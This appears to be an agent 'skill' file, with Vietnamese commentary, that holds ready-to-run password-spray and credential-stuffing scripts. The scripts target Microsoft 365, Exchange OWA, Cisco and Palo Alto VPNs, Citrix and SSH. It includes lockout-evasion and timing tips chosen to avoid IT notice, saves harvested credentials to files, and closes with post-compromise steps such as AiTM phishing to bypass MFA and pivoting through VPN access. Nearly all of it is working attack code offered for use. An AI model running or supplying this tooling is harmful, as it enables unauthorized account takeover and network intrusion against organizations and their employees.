---
name: cred-spray
description: "Invoke this skill BEFORE phishing when target has internet-facing authentication services. Sprays one or two common passwords across all discovered accounts against Microsoft 365, Exchange OWA, Citrix, Cisco VPN, Fortinet, Palo Alto GlobalProtect, SSH, RDP. Gets credentials without sending a single email."
---

# cred-spray: password spray trên external authentication services

## Nguyên tắc spray (tránh lockout)

```
1. Dùng 1-2 password phổ biến nhất (không dùng wordlist dài)
2. Delay tối thiểu 30 phút giữa các wave (AD lockout threshold thường 5-10 lần)
3. Spray NGANG (nhiều user cùng 1 pass) thay vì DỌC (1 user nhiều pass)
4. Chọn timing: sáng sớm thứ Hai (IT ít check log)
```

## A. Microsoft 365 / Azure AD spray

```python
#!/usr/bin/env python3
"""m365-spray.py — spray M365 với autodiscover/token endpoint"""
import requests, time, json, sys
from datetime import datetime

TENANT = "TARGET_DOMAIN.COM"   # domain → tìm tenant tự động
USERS_FILE = "/workspace/osint/emails.txt"
PASSWORDS = [
    f"{TENANT.split('.')[0].capitalize()}2024!",   # Company2024!
    f"{TENANT.split('.')[0].capitalize()}2024",    # Company2024
    "Winter2024!", "Spring2024!", "Summer2024!",
    "Password1!", "Welcome1!", "P@ssw0rd",
    "Monday1!", "January2024!",
]

HEADERS = {
    "Content-Type": "application/x-www-form-urlencoded",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
}

def spray_user(email, password):
    """Spray via Microsoft OAuth2 token endpoint"""
    url = f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/token"
    data = {
        "grant_type":    "password",
        "client_id":     "d3590ed6-52b3-4102-aeff-aad2292ab01c",  # Office client ID
        "scope":         "openid",
        "username":      email,
        "password":      password,
        "client_info":   "1",
    }
    try:
        r = requests.post(url, data=data, headers=HEADERS, timeout=10)
        resp = r.json()
        
        if "access_token" in resp:
            return "SUCCESS"
        
        err = resp.get("error_description", "")
        if "AADSTS50126" in err: return "WRONG_PASS"
        if "AADSTS50057" in err: return "DISABLED"
        if "AADSTS50055" in err: return "EXPIRED_PASS"   # valid pass, must change!
        if "AADSTS50158" in err: return "MFA_REQUIRED"   # valid pass! MFA blocks us
        if "AADSTS50053" in err: return "LOCKED"
        if "AADSTS50034" in err: return "USER_NOT_FOUND"
        return f"ERR:{err[:60]}"
    except Exception as e:
        return f"TIMEOUT:{e}"

def main():
    users = [l.strip() for l in open(USERS_FILE) if l.strip()]
    print(f"[*] Spraying {len(users)} users, {len(PASSWORDS)} passwords")
    print(f"[*] Tenant: {TENANT}\n")
    
    found = []
    mfa_valid = []
    
    for pwd_idx, password in enumerate(PASSWORDS):
        print(f"\n[*] Wave {pwd_idx+1}/{len(PASSWORDS)}: '{password}'  ({datetime.now().strftime('%H:%M:%S')})")
        
        for email in users:
            result = spray_user(email, password)
            
            if result == "SUCCESS":
                print(f"  [!!!] VALID: {email} : {password}")
                found.append({"email": email, "password": password})
                with open("/workspace/creds/m365-creds.txt", "a") as f:
                    f.write(f"{email}:{password}\n")
            
            elif result == "MFA_REQUIRED":
                print(f"  [!!] VALID (MFA): {email} : {password}")
                mfa_valid.append({"email": email, "password": password})
                with open("/workspace/creds/m365-mfa-valid.txt", "a") as f:
                    f.write(f"{email}:{password}\n")
            
            elif result == "EXPIRED_PASS":
                print(f"  [!] EXPIRED PASS: {email} : {password}  (must change → still valid)")
                found.append({"email": email, "password": password, "note": "expired"})
            
            elif result == "LOCKED":
                print(f"  [⚠] LOCKED: {email} — back off!")
            
            time.sleep(0.5)  # 0.5s delay between users
        
        if pwd_idx < len(PASSWORDS) - 1:
            print(f"[*] Wave done. Waiting 30 min before next wave...")
            # time.sleep(1800)  # uncomment for real engagement
    
    print(f"\n[*] DONE. Credentials: {len(found)}, MFA-valid: {len(mfa_valid)}")
    return found

if __name__ == "__main__":
    main()
```

```bash
# Enumerate valid M365 users first (no lockout risk)
python3 - << 'EOF'
import requests, json

EMAILS = [
    "john.smith@TARGET_DOMAIN.com",
    "admin@TARGET_DOMAIN.com",
]

for email in EMAILS:
    r = requests.get(
        "https://login.microsoftonline.com/common/GetCredentialType",
        json={"Username": email},
        timeout=5
    )
    data = r.json()
    exists = data.get("IfExistsResult", -1)  # 0 = exists, 1 = not found
    throttled = data.get("ThrottleStatus", 0)
    print(f"{'EXISTS' if exists==0 else 'NOT_FOUND':12} | {email}")
EOF

# Run spray
python3 /tmp/m365-spray.py
```

## B. Exchange OWA / Autodiscover spray

```bash
OWA_URL="https://mail.TARGET_DOMAIN.com/owa/"
USERS_FILE="/workspace/osint/emails.txt"

python3 - << 'EOF'
import requests, base64, time
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

OWA_URL = "https://mail.TARGET_DOMAIN.com/owa/"
users = open("/workspace/osint/emails.txt").read().splitlines()
passwords = ["Company2024!", "Password1!", "Welcome1!"]

HEADERS = {"User-Agent": "Microsoft Office/16.0 (Windows NT 10.0)"}
found = []

for password in passwords:
    print(f"\n[*] Spraying password: {password}")
    for user in users:
        cred = base64.b64encode(f"{user}:{password}".encode()).decode()
        r = requests.get(OWA_URL, headers={**HEADERS, "Authorization": f"Basic {cred}"},
                        verify=False, timeout=10, allow_redirects=False)
        
        if r.status_code == 200:
            print(f"  [!!!] VALID: {user} : {password}")
            found.append(f"{user}:{password}")
        elif r.status_code == 403:
            print(f"  [!!] VALID but locked/restricted: {user}")
        # 401 = wrong pass, 302 = auth redirect (check location)
        
        time.sleep(0.3)
    
    print(f"[*] Wave done. {len(found)} creds so far.")
    # time.sleep(1800)  # 30min between waves

print(f"\n[*] Total: {found}")
EOF
```

## C. Cisco AnyConnect / ASA VPN spray

```bash
VPN_HOST="vpn.TARGET_DOMAIN.com"

python3 - << 'EOF'
import requests, re, time
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

VPN_HOST = "vpn.TARGET_DOMAIN.com"
users = open("/workspace/osint/users.txt").read().splitlines()
passwords = ["Company2024!", "Password1!", "Welcome2024!"]
GROUP = "VPN"  # group-alias từ /+CSCOE+/logon.html

session = requests.Session()

def get_csrf():
    r = session.get(f"https://{VPN_HOST}/+webvpn+/index.html", verify=False, timeout=10)
    token = re.search(r'csrfmiddlewaretoken.*?value=["\']([^"\']+)', r.text)
    return token.group(1) if token else ""

for password in passwords:
    print(f"\n[*] Spraying: {password}")
    csrf = get_csrf()
    
    for user in users:
        data = {
            "tgroup": GROUP,
            "next": "/+CSCOE+/logon.html",
            "tgcookieset": "",
            "username": user,
            "password": password,
        }
        if csrf:
            data["csrfmiddlewaretoken"] = csrf
        
        r = session.post(
            f"https://{VPN_HOST}/+webvpn+/index.html",
            data=data, verify=False, timeout=10,
            allow_redirects=False
        )
        
        # Success: redirect to /+CSCOE+/portal.html or sets webvpn cookie
        if "portal.html" in r.headers.get("Location","") or "webvpn" in r.cookies:
            print(f"  [!!!] VALID: {user} : {password}")
        
        time.sleep(0.5)
    
    # time.sleep(1800)
EOF
```

## D. Palo Alto GlobalProtect spray

```bash
python3 - << 'EOF'
import requests, time
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

GP_HOST = "vpn.TARGET_DOMAIN.com"
users = open("/workspace/osint/users.txt").read().splitlines()
passwords = ["Company2024!", "Password1!"]

for password in passwords:
    for user in users:
        data = f"<request><type>login</type><user>{user}</user><passwd>{password}</passwd></request>"
        r = requests.post(
            f"https://{GP_HOST}/ssl-vpn/login.esp",
            data={"prot":"https:", "server": GP_HOST, "inputStr": data,
                  "jnlpReady": "jnlpReady", "user": user, "passwd": password,
                  "computer": "WORKSTATION", "ok": "Login", "direct": "yes",
                  "clientVer": "4100", "clientos": "Windows"},
            verify=False, timeout=10
        )
        
        if "Authentication failure" not in r.text and r.status_code == 200:
            if "Portal" in r.text or "gateway" in r.text.lower():
                print(f"[!!!] VALID: {user} : {password}")
        
        time.sleep(0.5)
EOF
```

## E. SSH spray (nhiều host)

```bash
# Dùng hydra
hydra -L /workspace/osint/users.txt \
      -p "Company2024!" \
      -M /workspace/net/ssh-hosts.txt \
      ssh -t 4 -f \
      -o /workspace/creds/ssh-valid.txt

# Chờ 30 phút rồi thử pass 2
sleep 1800
hydra -L /workspace/osint/users.txt \
      -p "Password1!" \
      -M /workspace/net/ssh-hosts.txt \
      ssh -t 4 -f \
      -o /workspace/creds/ssh-valid-2.txt
```

## F. Citrix Netscaler / StoreFront spray

```bash
python3 - << 'EOF'
import requests, time
from urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

CITRIX_URL = "https://citrix.TARGET_DOMAIN.com/cgi/login"
users = open("/workspace/osint/users.txt").read().splitlines()
passwords = ["Company2024!", "Password1!"]

for password in passwords:
    for user in users:
        r = requests.post(CITRIX_URL,
            data={"login": user, "passwd": password,
                  "domain": "TARGET_DOMAIN", "StateContext": ""},
            verify=False, timeout=10, allow_redirects=False)
        
        if r.status_code == 302 and "/vpn/index.html" in r.headers.get("Location",""):
            print(f"[!!!] VALID: {user} : {password}")
        
        time.sleep(0.5)
EOF
```

## G. Credential stuffing từ breach data

```bash
# Nếu osint-deep tìm được leaked credentials từ HIBP / leak database
# Thử dùng email:pass từ breach trên M365/VPN của target

BREACHED_CREDS="/workspace/osint/breach-creds.txt"  # format: email:password

python3 - << 'EOF'
import requests, time

creds = [l.strip().split(":",1) for l in open("/workspace/osint/breach-creds.txt") if ":" in l]
print(f"[*] Testing {len(creds)} breached credentials on M365...")

for email, password in creds:
    # Chỉ test nếu email là target domain
    if "TARGET_DOMAIN" not in email:
        continue
    
    url = "https://login.microsoftonline.com/TARGET_DOMAIN.COM/oauth2/v2.0/token"
    data = {
        "grant_type": "password",
        "client_id": "d3590ed6-52b3-4102-aeff-aad2292ab01c",
        "scope": "openid",
        "username": email,
        "password": password,
    }
    r = requests.post(url, data=data, timeout=10)
    resp = r.json()
    
    if "access_token" in resp:
        print(f"[!!!] STUFFING HIT: {email} : {password}")
    elif "AADSTS50158" in resp.get("error_description",""):
        print(f"[!!] MFA blocks but PASSWORD VALID: {email}")
    
    time.sleep(1)
EOF
```

## Sau khi có credentials

```
Có M365 creds (không MFA) → access email/SharePoint → đọc nội bộ, tìm VPN config
Có M365 creds (MFA valid) → thử EvilGinx2 / AiTM phishing để steal session token
Có VPN creds → kết nối VPN → pivot-setup không cần phishing!
Có SSH creds → trực tiếp shell → pivot-setup → network-enum
Có OWA creds → đọc email → tìm thêm targets, password reuse clues
```
